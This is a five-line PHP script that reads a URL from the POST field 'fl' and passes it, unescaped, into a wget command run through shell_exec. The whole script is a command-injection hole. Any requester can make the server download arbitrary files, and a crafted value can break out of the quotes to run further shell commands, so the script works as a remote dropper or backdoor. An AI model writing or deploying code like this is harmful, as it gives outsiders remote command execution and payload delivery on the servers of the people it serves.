<?php

$file_link = $_POST["fl"];
shell_exec("wget '".$file_link."'");

?>